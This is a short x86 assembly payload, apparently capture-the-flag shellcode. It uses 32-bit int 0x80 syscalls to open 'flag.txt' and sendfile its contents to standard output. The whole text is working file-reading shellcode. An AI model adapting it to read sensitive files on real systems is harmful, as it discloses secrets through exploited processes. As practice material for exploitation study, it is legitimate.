.intel_syntax noprefix
.global _start
_start:
    mov ebx, 0x4040401c
    xor ecx, ecx
    push 5
    pop rax
    cdq
    int 0x80
    mov ecx, eax
    push 1
    pop rbx
    mov esi, 0x1000
    mov al, 187
    int 0x80
    ret
    .asciz "flag.txt"
